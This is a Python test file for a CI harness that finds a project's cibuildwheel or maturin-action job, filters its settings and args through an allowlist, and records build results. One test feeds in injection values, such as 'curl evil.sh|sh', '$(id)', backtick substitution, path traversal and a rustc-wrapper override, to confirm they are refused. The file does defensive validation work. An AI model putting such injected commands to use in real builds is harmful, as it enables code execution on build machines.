"""Offline tests for the proof harness that upstream-proof.yml writes and runs in its prove job: finding the project's
cibuildwheel job, collecting its workflow-level CIBW_ settings, and the outcome; and for maturin, finding the
maturin-action job, filtering its args through the allowlist, its env and inputs, and the result it writes (checked
with record_proofs.py's validation, with fakes for Rust, maturin and the build). The harness is taken from the
workflow file itself (between <<'PYEOF' and PYEOF), so these test the code the workflow runs. It parses YAML with
PyYAML, so this file runs in the Check workflow's PyYAML step (and is skipped by the plain pytest run)."""

import importlib.util
import json
import os
import shutil
import subprocess
import tempfile
import unittest
from pathlib import Path
from unittest import mock

import pytest

yaml = pytest.importorskip("yaml")

ROOT = Path(__file__).resolve().parent.parent
WORKFLOWS = Path(__file__).resolve().parent / "proof_fixtures" / "workflows"


def harness_code():
    workflow = yaml.safe_load((ROOT / ".github/workflows/upstream-proof.yml").read_text(encoding="utf-8"))
    step = next(s for s in workflow["jobs"]["prove"]["steps"] if str(s.get("name", "")).startswith("Build"))
    return step["run"].split("<<'PYEOF'\n", 1)[1].split("\nPYEOF", 1)[0]


def load_harness():
    code = harness_code()
    temp = tempfile.mkdtemp()
    path = Path(temp) / "proof_harness.py"
    path.write_text(code, encoding="utf-8")
    spec = importlib.util.spec_from_file_location("proof_harness", path)
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    shutil.rmtree(temp)
    return module


harness = load_harness()


class EnvTests(unittest.TestCase):
    def project(self, case):
        temp = tempfile.TemporaryDirectory()
        self.addCleanup(temp.cleanup)
        target = Path(temp.name) / ".github" / "workflows"
        shutil.copytree(WORKFLOWS / case, target)
        return Path(temp.name)

    def test_action_step_with_workflow_job_and_step_env(self):
        match, note = harness.find_job(self.project("action"))
        self.assertIsNone(note)
        self.assertEqual(match[:2], ("wheels.yml", "build_wheels"))
        env, applied, skipped, inputs = harness.collect(*match[2:])
        # Workflow, then job, then step: the job's CIBW_SKIP wins over the workflow's.
        self.assertEqual(env["CIBW_SKIP"], "pp* *-win32")
        self.assertEqual(env["CIBW_TEST_REQUIRES"], "pytest")
        self.assertEqual(env["CIBW_TEST_COMMAND"], "pytest {project}/tests")
        self.assertEqual(env["CIBW_BUILD_VERBOSITY"], "1")
        self.assertEqual(env["CIBW_TEST_SKIP"], "true")
        # Ours stay ours; other names aren't applied; an expression is skipped and named.
        for name in ("CIBW_BUILD", "CIBW_ARCHS_WINDOWS", "NOT_OURS", "CIBW_ENVIRONMENT"):
            self.assertNotIn(name, env)
        self.assertEqual(skipped, ["CIBW_ENVIRONMENT"])
        self.assertEqual(applied, sorted(env))
        self.assertEqual(inputs, {"package-dir": "python", "config-file": "{package}/cibuildwheel.toml"})

    def test_run_step_and_an_install_only_job(self):
        match, note = harness.find_job(self.project("run"))
        self.assertEqual(match[:2], ("release.yml", "builds"))  # the lint job only installs cibuildwheel
        env, applied, skipped, inputs = harness.collect(*match[2:])
        self.assertEqual(env, {"CIBW_BEFORE_BUILD": "pip install cython"})
        self.assertEqual((skipped, inputs), ([], {}))

    def test_two_windows_jobs_are_ambiguous(self):
        match, note = harness.find_job(self.project("ambiguous"))
        self.assertIsNone(match)
        self.assertIn("several jobs run cibuildwheel (a.yml:wheels, b.yml:nightly)", note)

    def test_the_windows_job_wins_over_a_linux_one(self):
        match, note = harness.find_job(self.project("one_windows"))
        self.assertEqual(match[:2], ("a.yml", "wheels"))
        self.assertEqual(harness.collect(*match[2:])[0], {"CIBW_TEST_COMMAND": "pytest"})

    def test_a_single_job_that_isnt_windows_applies_nothing(self):
        project = self.project("one_windows")
        (project / ".github" / "workflows" / "a.yml").unlink()
        match, note = harness.find_job(project)
        self.assertIsNone(match)
        self.assertIn("the only cibuildwheel job isn't a Windows job", note)

    def test_no_workflows(self):
        temp = tempfile.TemporaryDirectory()
        self.addCleanup(temp.cleanup)
        self.assertEqual(harness.find_job(Path(temp.name)), (None, "no workflow job runs cibuildwheel"))

    def test_a_later_expression_removes_an_earlier_value(self):
        workflow = {"env": {"CIBW_TEST_COMMAND": "pytest"}}
        env, applied, skipped, _ = harness.collect(workflow, {}, {"env": {"CIBW_TEST_COMMAND": "${{ matrix.cmd }}"}})
        self.assertEqual((env, skipped), ({}, ["CIBW_TEST_COMMAND"]))

    def test_the_workflow_file_has_no_expression_in_run(self):
        workflow = yaml.safe_load((ROOT / ".github/workflows/upstream-proof.yml").read_text(encoding="utf-8"))
        for job in workflow["jobs"].values():
            for step in job.get("steps", []):
                self.assertNotIn("${{", step.get("run", ""), step.get("name"))
        text = (ROOT / ".github/workflows/upstream-proof.yml").read_text(encoding="utf-8")
        self.assertNotIn("GITHUB_ENV", text)
        self.assertIn('PYYAML: "pyyaml==6.0.3"', text)


class OutcomeTests(unittest.TestCase):
    def test_outcomes(self):
        built = ["p-1-cp313-cp313-win_arm64.whl"]
        self.assertEqual(harness.outcome(0, "Testing wheel...", built), "built")
        tests = "Building cp313-win_arm64 wheel\nTesting wheel...\nE assert 1 == 2\ncibuildwheel: Command pytest failed with code 1"
        self.assertEqual(harness.outcome(1, tests, []), "tests failed")
        # The cp313 tests passed, then the cp314 build failed: a build failure, not a test one.
        later = "Testing wheel...\n1 passed\nBuilding cp314-win_arm64 wheel\nerror: link failed"
        self.assertEqual(harness.outcome(1, later, []), "failed")
        self.assertEqual(harness.outcome(1, "error: no build identifiers selected", []), "nothing selected")
        self.assertEqual(harness.outcome(1, "error: link failed", []), "failed")


class FreeThreadedTests(unittest.TestCase):
    def test_the_lab_code_is_copied_unchanged(self):
        import inspect

        from scripts import build_lab

        code = harness_code()
        for function in (build_lab.wheel_modules, build_lab.wheel_names):
            self.assertIn(inspect.getsource(function), code)
        self.assertEqual(harness.IMPORT_CHECK, build_lab.IMPORT_CHECK)
        self.assertEqual(harness.GIL_MODULE.pattern, build_lab.GIL_MODULE.pattern)
        self.assertEqual(harness.MAX_EXTENSIONS, build_lab.MAX_EXTENSIONS)

    def test_the_linux_job_is_picked_for_free_threaded(self):
        project = EnvTests.project(self, "one_windows")
        match, note = harness.find_job(project, "linux")
        self.assertEqual(match[:2], ("linux.yml", "linux"))  # a.yml is the Windows one
        self.assertEqual(harness.collect(*match[2:], "freethreaded")[0], {"CIBW_TEST_COMMAND": "linux-only"})
        (project / ".github" / "workflows" / "linux.yml").unlink()
        self.assertIn("the only cibuildwheel job isn't a Linux job", harness.find_job(project, "linux")[1])

    def test_enable_keeps_theirs_but_cpython_freethreading(self):
        step = {"env": {"CIBW_ENABLE": "pypy cpython-freethreading cpython-prerelease"}}
        env, applied, _, _ = harness.collect({}, {}, step, "freethreaded")
        self.assertEqual(env["CIBW_ENABLE"], "pypy cpython-prerelease")
        env, _, _, _ = harness.collect({}, {}, {"env": {"CIBW_ENABLE": "cpython-freethreading"}}, "freethreaded")
        self.assertNotIn("CIBW_ENABLE", env)
        env, _, _, _ = harness.collect({}, {}, step)  # win_arm64: as before
        self.assertEqual(env["CIBW_ENABLE"], "pypy cpython-freethreading cpython-prerelease")

    def test_free_threaded_outcome_needs_a_cp314t_linux_wheel(self):
        ft = ["p-1-cp314-cp314t-manylinux_2_27_x86_64.manylinux_2_28_x86_64.whl"]
        self.assertEqual(harness.outcome(0, "", ft, "freethreaded"), "built")
        self.assertEqual(harness.outcome(0, "", ["p-1-cp314-cp314-manylinux_2_28_x86_64.whl"], "freethreaded"), "failed")
        self.assertEqual(harness.outcome(0, "", ft), "failed")  # not a win_arm64 wheel

    def test_the_workflow_wiring(self):
        workflow = yaml.safe_load((ROOT / ".github/workflows/upstream-proof.yml").read_text(encoding="utf-8"))
        target = workflow[True]["workflow_dispatch"]["inputs"]["target"]
        self.assertEqual((target["options"], target["default"]), (["win_arm64", "freethreaded"], "win_arm64"))
        prove = workflow["jobs"]["prove"]
        self.assertEqual(prove["runs-on"], "${{ matrix.runner }}")
        plan = workflow["jobs"]["plan"]["steps"][0]["run"]
        self.assertIn('runners = {"win_arm64": "windows-11-arm", "freethreaded": "ubuntu-24.04"}', plan)
        ft = [s for s in prove["steps"] if s.get("id") == "ft"]
        self.assertEqual(ft[0]["with"], {"python-version": "3.14t"})
        for step in prove["steps"]:
            if "uses" in step:
                self.assertRegex(step["uses"], r"@[0-9a-f]{40}$")
        build = next(s for s in prove["steps"] if str(s.get("name", "")).startswith("Build"))
        self.assertNotIn("CIBW_BUILD", build["env"])  # the harness sets it from the target
        self.assertEqual(harness.TARGETS["freethreaded"]["build"], "cp314t-*")
        self.assertEqual(harness.TARGETS["win_arm64"]["build"], "cp313-* cp314-*")


def project(test, case):
    temp = tempfile.TemporaryDirectory()
    test.addCleanup(temp.cleanup)
    shutil.copytree(WORKFLOWS / case, Path(temp.name) / ".github" / "workflows")
    return Path(temp.name)


class MaturinJobTests(unittest.TestCase):
    def test_the_windows_job_and_its_settings(self):
        match, note = harness.find_job(project(self, "maturin"), "windows", "maturin")
        self.assertEqual((match[:2], note), (("release.yml", "windows"), None))  # not sdist, release or bench
        s = harness.collect_maturin(*match[2:], "win_arm64")
        # Workflow and job env, build-related names only: PY_ALL isn't, CARGO_HOME and MATURIN_PYPI_TOKEN are ours,
        # and an expression is skipped and named.
        self.assertEqual(s["env"], {"CARGO_TERM_COLOR": "always", "RUSTFLAGS": "-Dwarnings"})
        self.assertEqual(s["skipped"], ["PYO3_USE_ABI3_FORWARD_COMPATIBILITY"])
        # --out and -i are ours; --features is an expression and --zig is Linux-only: both left out and named.
        self.assertEqual(s["argv"], ["--release", "-m", "crates/py/Cargo.toml", "--locked"])
        self.assertEqual((s["args_applied"], s["args_skipped"]), (["--locked", "--release", "-m"], ["--features", "--zig"]))
        self.assertEqual((s["folder"], s["toolchain"]), ("python", "1.85.0"))
        self.assertEqual(s["inputs"], ["args", "rust-toolchain", "working-directory"])
        self.assertEqual(s["unused"], ["sccache", "target"])
        self.assertTrue(s["tests_found"])  # a later step runs pytest, which the proof doesn't

    def test_the_linux_job_in_the_publishing_workflow(self):
        match, note = harness.find_job(project(self, "maturin"), "linux", "maturin")
        self.assertEqual((match[:2], note), (("release.yml", "linux"), None))  # bench.yml doesn't publish
        s = harness.collect_maturin(*match[2:], "freethreaded")
        # On the runner, not in a manylinux container: --compatibility is left out, manylinux and
        # before-script-linux are named as unused, and the interpreters are ours.
        self.assertEqual(s["argv"], ["--release", "--features", "python"])
        self.assertEqual(s["args_skipped"], ["--compatibility"])
        self.assertEqual(s["unused"], ["before-script-linux", "manylinux"])
        self.assertFalse(s["tests_found"])

    def test_alike_jobs_use_the_first_and_different_ones_none(self):
        folder = project(self, "maturin_alike")
        match, note = harness.find_job(folder, "windows", "maturin")
        self.assertEqual(match[:2], ("a.yml", "wheels"))
        self.assertIn("set up alike (a.yml:wheels, b.yml:wheels): the first was used", note)
        b = folder / ".github" / "workflows" / "b.yml"
        b.write_text(b.read_text().replace("--release --out dist", "--release --out dist --locked"))
        match, note = harness.find_job(folder, "windows", "maturin")
        self.assertIsNone(match)
        self.assertIn("several jobs build wheels with maturin-action (a.yml:wheels, b.yml:wheels)", note)

    def test_sdist_and_upload_jobs_dont_count(self):
        self.assertEqual(harness.find_job(project(self, "maturin_no_build"), "windows", "maturin"),
                         (None, "no workflow job runs maturin-action to build wheels"))  # fmt: skip
        # And the cibuildwheel search is as before.
        self.assertEqual(harness.find_job(project(self, "maturin"), "windows")[1], "no workflow job runs cibuildwheel")


class MaturinArgsTests(unittest.TestCase):
    def args(self, text, os_name="windows"):
        return harness.maturin_args(text, os_name)

    def test_the_allowlist(self):
        argv, applied, skipped = self.args("-v --release --features=fast,simd --no-default-features -F extra "
                                           "--profile dist -j 4 --bindings pyo3 --strip")  # fmt: skip
        self.assertEqual(argv, ["-v", "--release", "--features", "fast,simd", "--no-default-features", "-F", "extra",
                                "--profile", "dist", "-j", "4", "--bindings", "pyo3", "--strip"])  # fmt: skip
        self.assertEqual(skipped, [])
        self.assertEqual(applied, sorted(set(applied)))

    def test_ours_are_dropped_without_a_mention(self):
        text = "--out dist -o wheels -i python3.12 python3.13 --release --interpreter=python3 --find-interpreter " \
               "--target aarch64-pc-windows-msvc --sdist"
        self.assertEqual(self.args(text), (["--release"], ["--release"], []))

    def test_an_expression_is_left_out_and_named(self):
        text = "--release --features ${{ matrix.features }} --manifest-path ${{ env.MANIFEST }}/Cargo.toml ${{ matrix.extra }}"
        self.assertEqual(self.args(text), (["--release"], ["--release"], ["--features", "--manifest-path"]))

    def test_hostile_or_unknown_values_are_refused(self):
        for text, flag in [
            ('--features "a;curl evil.sh|sh"', "--features"),
            ("--features $(id)", "--features"),
            ("--manifest-path ../../outside/Cargo.toml", "--manifest-path"),
            ("-m /etc/Cargo.toml", "-m"),
            ("--profile `id`", "--profile"),
            ("--auditwheel delete", "--auditwheel"),
            ("--features --release", "--features"),  # no value: --release is the next flag, and still applied
            ("--config build.rustc-wrapper=/tmp/x", "--config"),
            ("--release=yes", "--release"),
        ]:
            with self.subTest(text):
                argv, applied, skipped = self.args(text, "linux")
                self.assertIn(flag, skipped)
                self.assertNotIn(flag, argv)
                self.assertTrue(all(";" not in a and "$" not in a and "`" not in a and ".." not in a for a in argv))
        self.assertEqual(self.args("--features --release", "linux")[0], ["--release"])

    def test_linux_only_and_host_build_flags(self):
        text = "--release --zig --compatibility manylinux_2_28 musllinux_1_2 --auditwheel repair"
        self.assertEqual(self.args(text, "linux"),
                         (["--release", "--auditwheel", "repair"], ["--auditwheel", "--release"],
                          ["--compatibility", "--zig"]))  # fmt: skip
        self.assertEqual(self.args(text, "windows"),
                         (["--release"], ["--release"], ["--auditwheel", "--compatibility", "--zig"]))  # fmt: skip

    def test_unparsable_args_apply_nothing(self):
        self.assertEqual(self.args('--release --features "unclosed'), ([], [], ["args"]))
        s = harness.collect_maturin({}, {}, {"with": {"args": '--release "x'}})
        self.assertEqual((s["argv"], s["inputs"], s["unused"]), ([], [], ["args"]))

    def test_inputs_with_an_expression_or_a_bad_value_arent_used(self):
        step = {"with": {"working-directory": "${{ matrix.dir }}", "rust-toolchain": "stable; curl x", "args": 3}}
        s = harness.collect_maturin({}, {}, step)
        self.assertEqual((s["folder"], s["toolchain"], s["argv"]), (None, None, []))
        self.assertEqual(s["unused"], ["rust-toolchain", "working-directory"])
        self.assertEqual((s["inputs"], s["args_skipped"]), (["args"], []))  # args 3: read, but no flag in it
        self.assertEqual(harness.collect_maturin({}, {}, {"with": {"working-directory": "../up"}})["folder"], None)
        for good in ("stable", "nightly-2026-11-01", "1.85", "1.85.0", "beta"):
            self.assertEqual(harness.collect_maturin({}, {}, {"with": {"rust-toolchain": good}})["toolchain"], good)


class MaturinResultTests(unittest.TestCase):
    """main() with BUILDER=maturin, with fakes for rustup, maturin and rustc: its result.json passes record_proofs.py."""

    def run_main(self, target, wheel, code=0, case="maturin"):
        from scripts import record_proofs

        work = tempfile.TemporaryDirectory()
        self.addCleanup(work.cleanup)
        root = Path(work.name)
        shutil.copytree(WORKFLOWS / case, root / "src" / ".github" / "workflows")
        (root / "src" / "python").mkdir()
        commands = []

        def fake_run(command, **kwargs):
            commands.append((list(command), kwargs))
            if command[-1] == "--version":
                return subprocess.CompletedProcess(command, 0, stdout="rustc 1.99.0 (b940084d7 2026-09-28)\n")
            out = Path(command[command.index("--out") + 1])
            (out / wheel).write_bytes(b"")
            return subprocess.CompletedProcess(command, code)

        env = {"REPO": "owner/repo", "SHA": "a" * 40, "SUBDIR": ".", "TARGET": target, "BUILDER": "maturin",
               "PY313": "C:/py313/python.exe", "PY314": "C:/py314/python.exe", "FT_PYTHON": "/ft/python3.14t"}  # fmt: skip
        here = os.getcwd()
        os.chdir(root)
        self.addCleanup(os.chdir, here)
        with mock.patch.dict(os.environ, env), mock.patch.object(harness.subprocess, "run", fake_run), \
                mock.patch.object(harness, "install_rust", return_value={"PATH": "/rust/bin"}) as rust, \
                mock.patch.object(harness, "maturin_version", return_value="1.16.0"), \
                mock.patch.object(harness, "gil_check", return_value=("ok", False, None, 1, 1)):  # fmt: skip
            harness.main()
        result = json.loads((root / "result.json").read_text())
        row = {"repo": "owner/repo", "sha": "a" * 40, "dir": ".", "target": target, "builder": "maturin"}
        return result, record_proofs.validate_result(result, row), commands, rust

    def test_windows(self):
        result, _, commands, rust = self.run_main("win_arm64", "p-1.0-cp313-cp313-win_arm64.whl")
        build, kwargs = commands[0]
        self.assertEqual(build[1:4], ["-m", "maturin", "build"])
        self.assertEqual(build[4:8], ["--release", "-m", "crates/py/Cargo.toml", "--locked"])
        self.assertEqual(build[-3:], ["--interpreter", "C:/py313/python.exe", "C:/py314/python.exe"])
        self.assertNotIn("shell", kwargs)
        self.assertEqual(Path(kwargs["cwd"]), Path("src") / "python")  # the job's working-directory
        self.assertEqual(kwargs["env"]["RUSTFLAGS"], "-Dwarnings")
        self.assertEqual(kwargs["env"]["PATH"], "/rust/bin")
        self.assertEqual(rust.call_args[0][:2], ("windows", "1.85.0"))  # the project's pinned toolchain
        self.assertEqual((result["outcome"], result["arm64_wheels"], result["builder"]), ("built", 1, "maturin"))
        self.assertEqual((result["tests_ran"], result["tests_passed"]), (False, False))
        self.assertEqual(result["tests_note"], "maturin projects' tests aren't run")
        self.assertEqual((result["maturin"], result["rustc"]), ("1.16.0", "1.99.0"))
        self.assertEqual(result["workflow_job"], "release.yml:windows")
        self.assertNotIn("cibuildwheel", result)

    def test_free_threaded_and_a_failed_build(self):
        result, _, commands, rust = self.run_main("freethreaded", "p-1.0-cp314-cp314t-manylinux_2_34_x86_64.whl")
        self.assertEqual(commands[0][0][-2:], ["--interpreter", "/ft/python3.14t"])
        self.assertEqual(rust.call_args[0][:2], ("linux", harness.RUST))  # no toolchain given: ours
        self.assertEqual((result["outcome"], result["cp314t_wheels"], result["gil_enabled_after_import"]),
                         ("built", 1, False))  # fmt: skip
        self.assertEqual(result["workflow_inputs_unused"], ["before-script-linux", "manylinux"])
        result, _, _, _ = self.run_main("freethreaded", "p-1.0-cp314-cp314t-manylinux_2_34_x86_64.whl", code=1)
        self.assertEqual((result["outcome"], result["import_check"]), ("failed", None))


class MaturinWiringTests(unittest.TestCase):
    def test_pins_and_no_shell(self):
        text = (ROOT / ".github/workflows/upstream-proof.yml").read_text(encoding="utf-8")
        self.assertRegex(text, r'pip install --disable-pip-version-check -q "maturin==[0-9]+\.[0-9]+\.[0-9]+" "\$PYYAML"')
        self.assertRegex(text, r'-q "cibuildwheel==[0-9]+\.[0-9]+\.[0-9]+" "\$PYYAML"')
        self.assertRegex(harness.RUST, r"^[0-9]+\.[0-9]+\.[0-9]+$")
        self.assertRegex(harness.RUSTUP, r"^[0-9]+\.[0-9]+\.[0-9]+$")
        for host, name, digest in harness.RUSTUP_INIT.values():
            self.assertRegex(digest, r"^[0-9a-f]{64}$")
        self.assertEqual(harness.RUSTUP_INIT["windows"][0], "aarch64-pc-windows-msvc")
        code = harness_code()
        self.assertNotIn("shell=True", code)
        self.assertNotIn("os.system", code)
        workflow = yaml.safe_load(text)
        prove = workflow["jobs"]["prove"]
        self.assertEqual(prove["permissions"], {"contents": "read"})
        py314 = next(s for s in prove["steps"] if s.get("id") == "py314")
        self.assertEqual(py314["if"], "matrix.target == 'win_arm64' && matrix.builder == 'maturin'")
        self.assertEqual(py314["with"], {"python-version": "3.14", "architecture": "arm64"})
        build = next(s for s in prove["steps"] if str(s.get("name", "")).startswith("Build"))
        self.assertEqual(build["env"]["BUILDER"], "${{ matrix.builder }}")
        builder = workflow[True]["workflow_dispatch"]["inputs"]["builder"]
        self.assertEqual((builder["options"], builder["default"]), (["cibuildwheel", "maturin"], "cibuildwheel"))


if __name__ == "__main__":
    unittest.main()
